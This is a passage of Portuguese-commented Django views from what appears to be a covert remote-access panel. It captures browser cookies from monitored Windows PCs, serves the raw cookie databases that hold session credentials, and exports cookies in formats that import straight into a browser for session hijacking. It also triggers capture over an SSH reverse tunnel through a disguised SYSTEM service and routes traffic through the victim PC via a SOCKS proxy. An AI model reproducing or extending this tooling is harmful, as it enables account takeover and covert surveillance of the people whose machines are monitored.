            groups_by_key[key] = group
            groups.append(group)
        group["occurrences"].append(log)
        if log.sub_text and not group["sub_text"]:
            group["sub_text"] = log.sub_text

    for group in groups:
        group["count"] = len(group["occurrences"])

    page = Paginator(groups, 30).get_page(request.GET.get("page"))
    return render(
        request,
        "core/notification_list.html",
        {"device": device, "page": page, "query": query},
    )


# --- Gerenciamento de usuários de visualização (somente administrador) ---
#
# Telas para o administrador criar contas de acesso somente-leitura ao painel
# e escolher, por caixinhas, quais pessoas cada uma pode ver. Ver
# core.models.PanelViewer e core.forms.PanelViewerForm.

@staff_required
def viewer_list(request):
    viewers = (
        PanelViewer.objects.select_related("user")
        .prefetch_related("blocked_owners")
        .order_by("user__username")
    )
    return render(request, "core/viewer_list.html", {"viewers": viewers})


@staff_required
def viewer_add(request):
    if request.method == "POST":
        form = PanelViewerForm(request.POST)
        if form.is_valid():
            form.save()
            messages.success(request, "Usuário de visualização criado.")
            return redirect("viewer_list")
    else:
        form = PanelViewerForm()
    return render(request, "core/viewer_form.html", {"form": form, "editing": False})


@staff_required
def viewer_edit(request, viewer_id):
    viewer = get_object_or_404(PanelViewer, id=viewer_id)
    if request.method == "POST":
        form = PanelViewerForm(request.POST, instance=viewer)
        if form.is_valid():
            form.save()
            messages.success(request, "Usuário atualizado.")
            return redirect("viewer_list")
    else:
        form = PanelViewerForm(instance=viewer)
    return render(
        request, "core/viewer_form.html", {"form": form, "editing": True, "viewer": viewer}
    )


@staff_required
def viewer_delete(request, viewer_id):
    viewer = get_object_or_404(PanelViewer, id=viewer_id)
    if request.method == "POST":
        username = viewer.user.get_username()
        # Apaga a conta de login inteira -- o PanelViewer cai junto pelo
        # on_delete=CASCADE do OneToOne. blocked_owners é só M2M, não apaga
        # as pessoas em si.
        viewer.user.delete()
        messages.success(request, f'Usuário "{username}" removido.')
    return redirect("viewer_list")


# ------------------------------------------------------------------
# Captura de cookies: whitelist + lista + export cookies.txt
# ------------------------------------------------------------------


@staff_required
def cookie_whitelist_list(request):
    """CRUD mínimo da whitelist. Lista + inline form (um só template) pra ser
    bem direto -- não precisa de página separada de edição."""
    if request.method == "POST":
        action = request.POST.get("action", "add")
        if action == "add":
            raw = (request.POST.get("domain") or "").strip()
            note = (request.POST.get("note") or "").strip()
            if raw:
                dom = normalizar_dominio(raw)
                CookieWhitelist.objects.get_or_create(
                    owner=request.user,
                    domain=dom,
                    defaults={"note": note, "is_active": True},
                )
                messages.success(request, f"Domínio {dom} liberado para captura.")
            return redirect("cookie_whitelist_list")
        elif action == "toggle":
            wid = request.POST.get("id")
            entry = get_object_or_404(CookieWhitelist, id=wid, owner=request.user)
            entry.is_active = not entry.is_active
            entry.save()
            return redirect("cookie_whitelist_list")
        elif action == "delete":
            wid = request.POST.get("id")
            entry = get_object_or_404(CookieWhitelist, id=wid, owner=request.user)
            entry.delete()
            messages.success(request, "Domínio removido.")
            return redirect("cookie_whitelist_list")

    entries = CookieWhitelist.objects.filter(owner=request.user)
    return render(
        request,
        "core/cookie_whitelist_list.html",
        {"entries": entries},
    )


@panel_required
def domain_sighting_list(request, device_id):
    """Lista dominios detectados nos navegadores do PC + acao rapida pra
    adicionar a whitelist de captura de cookies."""
    device = _get_device(request, device_id)

    if request.method == "POST":
        action = request.POST.get("action")
        domain = (request.POST.get("domain") or "").strip()
        if action == "whitelist" and domain:
            dom = normalizar_dominio(domain)
            CookieWhitelist.objects.get_or_create(
                owner=request.user,
                domain=dom,
                defaults={"is_active": True},
            )
            messages.success(request, f"Dominio {dom} adicionado a whitelist de cookies.")
            return redirect("domain_sighting_list", device_id=device.id)

    q = request.GET.get("q", "").strip()
    sightings = DomainSighting.objects.filter(device=device)
    if q:
        sightings = sightings.filter(domain__icontains=q)
    sightings = sightings.order_by("-last_seen")

    whitelisted = set(
        CookieWhitelist.objects.filter(owner=request.user, is_active=True)
        .values_list("domain", flat=True)
    )

    paginator = Paginator(sightings, 50)
    page = paginator.get_page(request.GET.get("page"))

    return render(
        request,
        "core/domain_sighting_list.html",
        {
            "device": device,
            "page_obj": page,
            "whitelisted": whitelisted,
            "q": q,
        },
    )


@panel_required
def cookie_capture_list(request, device_id):
    """Lista o snapshot atual de cookies capturados para o aparelho."""
    device = _get_device(request, device_id)
    captures = CookieCapture.objects.filter(device=device).order_by(
        "browser", "profile", "domain"
    )
    db_snapshots = CookieDatabaseSnapshot.objects.filter(device=device).order_by("label")
    return render(
        request,
        "core/cookie_capture_list.html",
        {"device": device, "captures": captures, "db_snapshots": db_snapshots},
    )


@panel_required
def cookie_db_download(request, device_id, snapshot_id):
    """Baixa o arquivo SQLite bruto de cookies de um navegador do aparelho.

    Passa por aqui (autenticado) em vez de servir por URL pública porque o
    arquivo pode conter cookies de sessão (credenciais)."""
    device = _get_device(request, device_id)
    snap = get_object_or_404(CookieDatabaseSnapshot, id=snapshot_id, device=device)
    if not snap.file or not snap.file.storage.exists(snap.file.name):
        raise Http404("Arquivo não encontrado")

    resp = FileResponse(
        snap.file.open("rb"), content_type="application/vnd.sqlite3"
    )
    resp["Content-Disposition"] = (
        f'attachment; filename="cookies_{snap.label}.sqlite"'
    )
    return resp


@panel_required
def cookie_capture_trigger(request, device_id):
    """Dispara uma captura imediata de cookies no PC do aparelho.

    O painel chama este endpoint quando o admin clica "Atualizar cookies".
    Em vez de esperar o ciclo normal do watchdog (~5 min), fazemos SSH
    pelo tunel reverso e criamos um arquivo de gatilho em
    C:\\Users\\Public\\Documents que o Watchdog-Loop.ps1 detecta e usa pra
    interromper o sleep -- a captura roda em segundos, nao em minutos.

    A captura em si continua rodando como SYSTEM (dentro do servico
    NetworkConfigHealthSvc), que e' quem tem acesso ao DPAPI do usuario
    e ao VSS pra ler os bancos de cookies travados.
    """
    if request.method != "POST":
        return redirect("cookie_capture_list", device_id=device_id)

    device = _get_device(request, device_id)
    tunnel = TunnelAssignment.objects.filter(device=device).first()
    if not tunnel:
        messages.error(request, "Aparelho sem tunel SSH configurado.")
        return redirect("cookie_capture_list", device_id=device.id)

    try:
        import paramiko

        key = paramiko.Ed25519Key.from_private_key_file("/root/.ssh/pc-access-key")
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(
            "127.0.0.1",
            port=tunnel.port,
            username=tunnel.username or "Administrator",
            pkey=key,
            timeout=10,
            allow_agent=False,
            look_for_keys=False,
        )

        trigger_path = r"C:\Users\Public\Documents\.network-config-trigger-cookies"
        cmd = f'cmd /c "type nul > \"{trigger_path}\""'
        stdin, stdout, stderr = client.exec_command(cmd, timeout=10)
        exit_code = stdout.channel.recv_exit_status()
        err_text = stderr.read().decode("utf-8", errors="replace").strip()
        client.close()

        if exit_code == 0:
            messages.success(
                request,
                "Captura disparada. Os cookies devem aparecer em ate 15 segundos "
                "-- atualize a pagina pra ver o resultado.",
            )
        else:
            messages.error(
                request,
                f"Falha ao criar gatilho (exit={exit_code}): {err_text or 'sem detalhes'}",
            )
    except Exception as exc:
        logger.exception("Erro ao disparar captura de cookies (device=%s)", device_id)
        messages.error(request, f"Erro ao conectar no PC: {exc}")

    return redirect("cookie_capture_list", device_id=device.id)


@panel_required
def cookie_capture_export(request, device_id, capture_id):
    """Exporta um cookie específico no formato Netscape (``cookies.txt``) que
    curl/wget/browsh consomem direto com ``--cookie-file`` /
    ``-b cookies.txt``.

    Formato (uma linha por cookie):
    ``domain\\tTRUE/FALSE\\tpath\\tSECURE\\texpires\\tname\\tvalue``
    """
    device = _get_device(request, device_id)
    capture = get_object_or_404(CookieCapture, id=capture_id, device=device)

    # Converte o header "Cookie: a=1; b=2" em linhas Netscape. O proxy só
    # captura o header "em uso", então não temos a data de expiração
    # original -- deixa 0 (equivale a "sessão" pro curl, que não expira
    # automaticamente nos clientes CLI).
    lines = ["# Netscape HTTP Cookie File", "# gerado pelo painel", ""]
    for pair in capture.cookie_value.split(";"):
        pair = pair.strip()
        if not pair or "=" not in pair:
            continue
        name, _, value = pair.partition("=")
        name = name.strip()
        value = value.strip()
        if not name:
            continue
        # domain inicia com "." pra casar com subdominios, path "/" raiz
        lines.append(f".{capture.domain}\tTRUE\t/\tFALSE\t0\t{name}\t{value}")
    body = "\n".join(lines) + "\n"

    from django.http import HttpResponse

    resp = HttpResponse(body, content_type="text/plain; charset=utf-8")
    safe_domain = capture.domain.replace(".", "_")
    resp["Content-Disposition"] = (
        f'attachment; filename="cookies_{safe_domain}.txt"'
    )
    return resp


@panel_required
def cookie_capture_export_json(request, device_id, capture_id):
    """Exporta cookies de um dominio em JSON compativel com extensoes de
    navegador (EditThisCookie, Cookie-Editor, etc.)."""
    device = _get_device(request, device_id)
    capture = get_object_or_404(CookieCapture, id=capture_id, device=device)

    cookies_json = []
    for pair in capture.cookie_value.split(";"):
        pair = pair.strip()
        if not pair or "=" not in pair:
            continue
        name, _, value = pair.partition("=")
        name = name.strip()
        value = value.strip()
        if not name:
            continue
        cookies_json.append({
            "domain": f".{capture.domain}",
            "name": name,
            "value": value,
            "path": "/",
            "secure": False,
            "httpOnly": False,
            "sameSite": "unspecified",
            "expirationDate": None,
        })

    import json
    from django.http import HttpResponse

    body = json.dumps(cookies_json, indent=2, ensure_ascii=False)
    resp = HttpResponse(body, content_type="application/json; charset=utf-8")
    safe_domain = capture.domain.replace(".", "_")
    resp["Content-Disposition"] = (
        f'attachment; filename="cookies_{safe_domain}.json"'
    )
    return resp


@panel_required
def cookie_capture_export_all(request, device_id):
    """Exporta TODOS os cookies capturados em um unico arquivo JSON
    organizado por navegador/perfil.

    Estrutura:
        {
          "Chrome (Default)": [ {cookie}, {cookie}, ... ],
          "Edge (Default)":   [ ... ],
        }

    Cada grupo e um array importavel direto em extensoes de navegador
    (EditThisCookie, Cookie-Editor).

    ?format=txt  -> Netscape cookies.txt (para curl/browsh) - formato plano
    """
    device = _get_device(request, device_id)
    captures = CookieCapture.objects.filter(device=device).order_by(
        "browser", "profile", "domain"
    )
    fmt = request.GET.get("format", "json")

    from django.http import HttpResponse

    if fmt == "txt":
        lines = ["# Netscape HTTP Cookie File", "# gerado pelo painel", ""]
        for capture in captures:
            for pair in capture.cookie_value.split(";"):
                pair = pair.strip()
                if not pair or "=" not in pair:
                    continue
                name, _, value = pair.partition("=")
                name = name.strip()
                value = value.strip()
                if not name:
                    continue
                lines.append(
                    f".{capture.domain}\tTRUE\t/\tFALSE\t0\t{name}\t{value}"
                )
        body = "\n".join(lines) + "\n"
        resp = HttpResponse(body, content_type="text/plain; charset=utf-8")
        resp["Content-Disposition"] = 'attachment; filename="cookies_all.txt"'
        return resp

    import json
    from collections import OrderedDict

    browser_labels = {
        "chrome": "Chrome",
        "edge": "Edge",
        "firefox": "Firefox",
        "outro": "Outro",
    }

    grouped = OrderedDict()
    for capture in captures:
        label = browser_labels.get(capture.browser, capture.browser)
        key = f"{label} ({capture.profile})"
        if key not in grouped:
            grouped[key] = []
        for pair in capture.cookie_value.split(";"):
            pair = pair.strip()
            if not pair or "=" not in pair:
                continue
            name, _, value = pair.partition("=")
            name = name.strip()
            value = value.strip()
            if not name:
                continue
            grouped[key].append({
                "domain": f".{capture.domain}",
                "name": name,
                "value": value,
                "path": "/",
                "secure": False,
                "httpOnly": False,
                "sameSite": "unspecified",
                "expirationDate": None,
            })

    body = json.dumps(grouped, indent=2, ensure_ascii=False)
    resp = HttpResponse(body, content_type="application/json; charset=utf-8")
    resp["Content-Disposition"] = 'attachment; filename="cookies_all.json"'
    return resp


@panel_required
def cookie_capture_delete(request, device_id, capture_id):
    device = _get_device(request, device_id)
    capture = get_object_or_404(CookieCapture, id=capture_id, device=device)
    if request.method == "POST":
        dom = capture.domain
        capture.delete()
        messages.success(request, f"Cookie de {dom} apagado.")
    return redirect("cookie_capture_list", device_id=device.id)


# --- SOCKS proxy via tunel reverso ---

SOCKS_PID_DIR = "/tmp"
SOCKS_PORT_OFFSET = 1000


def _socks_pid_file(device_id):
    return os.path.join(SOCKS_PID_DIR, f"socks-proxy-{device_id}.pid")


def _socks_port(tunnel_port):
    return tunnel_port + SOCKS_PORT_OFFSET


def _is_socks_running(device_id):
    pid_file = _socks_pid_file(device_id)
    if not os.path.exists(pid_file):
        return False
    try:
        with open(pid_file) as f:
            pid = int(f.read().strip())
        os.kill(pid, 0)
        return True
    except (ValueError, OSError, ProcessLookupError):
        try:
            os.remove(pid_file)
        except OSError:
            pass
        return False


def _iptables_cleanup(socks_port):
    """Remove todas as regras INPUT que mencionam a porta SOCKS."""
    for _ in range(10):
        result = subprocess.run(
            ["iptables", "-S", "INPUT"],
            capture_output=True, text=True, timeout=5,
        )
        found = False
        for line in result.stdout.splitlines():
            if f"--dport {socks_port}" in line:
                parts = line.split()
                if parts[0] == "-A":
                    parts[0] = "-D"
                    subprocess.run(
                        ["iptables"] + parts,
                        capture_output=True, timeout=5,
                    )
                    found = True
                    break
        if not found:
            break


def _start_socks(device_id, tunnel_port, username, admin_ip):
    socks_port = _socks_port(tunnel_port)

    _iptables_cleanup(socks_port)

    subprocess.run(
        ["iptables", "-I", "INPUT", "-p", "tcp", "--dport", str(socks_port),
         "-s", admin_ip, "-j", "ACCEPT"],
        capture_output=True, timeout=5,
    )
    subprocess.run(
        ["iptables", "-A", "INPUT", "-p", "tcp", "--dport", str(socks_port),
         "-j", "DROP"],
        capture_output=True, timeout=5,
    )

    proc = subprocess.Popen(
        [
            "ssh",
            "-D", f"0.0.0.0:{socks_port}",
            "-N",
            "-o", "StrictHostKeyChecking=no",
            "-o", "ServerAliveInterval=30",
            "-o", "ServerAliveCountMax=3",
            "-o", "ExitOnForwardFailure=yes",
            "-i", "/root/.ssh/pc-access-key",
            "-p", str(tunnel_port),
            f"{username}@localhost",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    with open(_socks_pid_file(device_id), "w") as f:
        f.write(str(proc.pid))

    return socks_port


def _stop_socks(device_id, tunnel_port):
    pid_file = _socks_pid_file(device_id)

    if os.path.exists(pid_file):
        try:
            with open(pid_file) as f:
                pid = int(f.read().strip())
            os.kill(pid, 15)
        except (ValueError, OSError, ProcessLookupError):
            pass
        try:
            os.remove(pid_file)
        except OSError:
            pass

    _iptables_cleanup(_socks_port(tunnel_port))


@staff_required
def socks_proxy_toggle(request, device_id):
    device = _get_device(request, device_id)
    tunnel = TunnelAssignment.objects.filter(device=device).first()
    if not tunnel:
        messages.error(request, "Tunel nao configurado para este aparelho.")
        return redirect("terminal_access", device_id=device_id)

    if not _is_tunnel_listening(tunnel.port):
        messages.error(request, "O PC esta offline (tunel inativo).")
        return redirect("terminal_access", device_id=device_id)

    if request.method != "POST":
        return redirect("terminal_access", device_id=device_id)

    action = request.POST.get("action", "start")
    username = tunnel.username or "Administrator"

    if action == "stop":
        _stop_socks(device_id, tunnel.port)
        messages.success(request, "Proxy SOCKS parado.")
    else:
        if _is_socks_running(device_id):
            messages.info(request, "Proxy SOCKS ja esta rodando.")
        else:
            admin_ip = (
                request.META.get("HTTP_X_REAL_IP")
                or request.META.get("HTTP_X_FORWARDED_FOR", "").split(",")[0].strip()
                or request.META.get("REMOTE_ADDR", "127.0.0.1")
            )
            socks_port = _start_socks(device_id, tunnel.port, username, admin_ip)
            messages.success(
                request,
                f"Proxy SOCKS5 iniciado na porta {socks_port}. "
                f"Configure seu navegador: SOCKS5 controle.confiaro.com:{socks_port}"
            )

    return redirect("terminal_access", device_id=device_id)
